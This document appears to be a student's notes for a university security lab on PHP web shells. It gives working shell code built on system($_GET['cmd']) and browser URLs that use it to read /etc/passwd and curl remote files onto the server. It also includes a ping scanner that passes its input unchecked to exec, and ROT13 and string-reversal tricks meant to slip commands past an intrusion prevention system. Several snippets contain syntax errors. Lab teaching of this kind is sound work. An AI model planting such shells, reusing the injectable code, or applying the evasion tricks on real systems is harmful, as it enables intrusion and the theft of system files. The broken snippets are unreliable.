* SEC335_Lab 9-1: PHP Shell Lab-Class Activity (April 1st, 2021) ==> The understanding here is that you will have to learn to use a shell by other means, particularly PHP... the main focus here is that we are to learn how to use the PHP Shell to enter through means of a PHP Web shell.
## Getting Apache Base VM
* Actually getting the VM is one thing, but you are going to want to make sure that when you boot the system up that you run **dhclient** to get an IP for the system (dhclient -r if you need to release and get a new IP) and then **systemctl start httpd** and **systemctl status httpd** to start and check to make sure HTTPD is running. If you want to, make sure you do **systemctl enable httpd** to enable httpd on boot. 
* Test access by using a box (Kali box, as an example) and entering in the IP. It would be recommended if you do a Linux system. Test connectivity by pinging between the boxes.
## Building a simple PHP shell 
* In /var/www/html, create a .PHP file (you are limited on the Apache box to vi, but you can install vim or nano if you want). The file can be in an HTML style (consisting on html/head/title/body) or not, I personally did the first time around. Otherwise you can add the following script (PHP script)-- between <body> and </body> if with the HTML style or just <?php <code> ?> if without.
- < ?php (but more like <?php, without the space-- it treats it more like code if the < and ?php are connected.)
- system($_GET['cmd']);
- ?>
* If this works, use the same IP you tried to access the Apache server with before (192.168.80.139, for example) and run the following URL syntax:
- 192.168.80.139/<name, such as test>.php?cmd=cat '/etc/passwd' (although don't forget, any spaces should generally include %20 to act as a blank space, so this may look more like **cat%20'/etc/passwd'**
* If you have any issues moving forward, make sure you check /var/log/httpd/error.log or /var/log/httpd/access.log 
## PHP Ping Scanner 
### Part 1: Simple Ping
* Using the same script from above, you should be able to ping another IP-- if this is true, use the URL syntax on a browser:
- 192.168.80.139/test.php?cmd=ping -c3 192.168.80.137 (or any other IP that may/may not be alive on your system-- output on the website should show if the pings went through or not). **DON'T FORGET YOUR %encoding WHEN NECESSARY!**
* If you aren't 100% sure, run a Wireshark capture to make sure (filtering specifically ICMP packets) to make sure there are Echo (ping) requests and Echo (ping) replies. (If you do -c3, you should get 6 packets in total). 
### Part 2: Lightweight Scanner
* Using somewhat similar syntax, you can create another PHP file with the following syntax 
- (<?php
- system($_GET['cmd']);
- $ip = $_GET['ip]; (this sets the variable IP that you will call in the script)
- exec('ping -c3 ' .$ip, $outcome, $status);
- if (0 == $status) {
- $status = "alive";
- } else {
- $status ="dead";
- }
- echo "The IP address, $ip, is ".$status;
- ?> 
* The URL syntax (on the website) will look like <ip.url>/<name>.php?cmd=ping&ip=<ip>, which if working correctly, will show boxes you DO have up reporting back alive whilst ones you DON'T have up report dead. 
## PHP Web Shell using minimal "letters" 
* In the script, set the variables like: 
- (<?php
- $_ = ($_GET['_']);
- $__ = ($_GET[__];
- $_($__);
- ?>
* You will want to use the following syntax to make it work:
- <ip>/<name>.php?_=system&__=(cat%20/etc/passwd)
## Using the previous script to download files to the web server 
* For me personally, this was done by doing:
- (On one line) 192.168.88.136/test2.php?_=system&__=curl www.weathergraphics.com/nws/sample/050830xx_nws_now.txt -o /tmp/testcurl4.txt -o /tmp/testcurl4.txt, although running it without the -o would just show what was on the site. 
* To check if any, if not all the files you saved using -o /tmp/filename.extension worked, run:
- <ip>/<name>.php?_=system&__=(ls /tmp), which should show you the files, although you would have to replace ls /tmp with cat /tmp/filename.extension to actually see what was in the file)
## Obsfucation of passed parameters to avoid IPS
* The first syntax here is just using strrev (syntax would look a lot like the web shell script, HOWEVER, you will make the line before ?> this:
- $_(strrev($__));
* Accessing this by means of browser execution, you will run:
- 192.168.88.136/obs.php?_=system&__=dwssap/cte/ tac (%encoding where necessary, but essentially you are just doing cat /etc/passwd backward-- this one is simple enough)
* But what about other techniques? How do they work? I won't show many, but I will show ROT13 (Caesar Cipher with a +13 shift) which uses the same logic as the webshell, but again, before you get to the ?> line, you will change the $_($__); line to be: 
- $_(str_rot13($__));
* Which on the browser, looks like:
- 192.168.88.136/obs.php?_=system&__=png /rgp/cnffjq (you will have to encode this so you know what cat /etc/passwd is as a ROT13)
* And of course, by running the same logic as you did for the cat /etc/passwd before will not work since this has been set-- you can try, but you will get nothing back as a result. 
